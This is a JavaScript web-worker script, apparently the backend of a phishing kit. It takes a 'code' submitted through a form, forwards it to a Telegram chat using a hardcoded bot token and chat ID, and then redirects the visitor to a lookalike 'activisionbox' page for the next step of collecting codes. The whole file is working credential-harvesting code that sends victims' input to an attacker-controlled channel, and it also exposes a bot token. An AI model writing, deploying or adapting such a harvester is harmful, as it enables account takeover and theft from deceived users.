addEventListener('fetch', event => {
  event.respondWith(handleRequest(event.request));
});

async function handleRequest(request) {
  if (request.method === 'POST') {
    const formData = await request.formData();
    const code = formData.get('code');

    if (!code) {
      return new Response('Error: No code provided.', { status: 400 });
    }

    // Escape HTML (similar to htmlspecialchars)
    const escapeHtml = (text) => {
      const map = {
        '&': '&amp;',
        '<': '&lt;',
        '>': '&gt;',
        '"': '&quot;',
        "'": '&#039;'
      };
      return text.replace(/[&<>"']/g, m => map[m]);
    };
    const escapedCode = escapeHtml(code);

    // Telegram config
    const botToken = '7659827523:AAGeoF_-0LWoHMLVXb-1IbPupfRUpCQpoVs';
    const chatId = '-1003141943398';
    const message = `<b>𝚗𝚎𝚠 𝚖𝚎𝚜𝚜𝚊𝚐𝚎</b>\n====================\n<b>Code Change:</b> ${escapedCode}\n===================`;

    // Send to Telegram
    const telegramApiUrl = `https://api.telegram.org/bot${botToken}/sendMessage`;
    const response = await fetch(telegramApiUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        chat_id: chatId,
        text: message,
        parse_mode: 'HTML'
      })
    });

    if (response.ok) {
      return Response.redirect('https://activisionbox.xyz/stepGetCode.html', 302);
    } else {
      return new Response('Error sending to Telegram.', { status: 500 });
    }
  }
  return new Response('Method not allowed.', { status: 405 });
}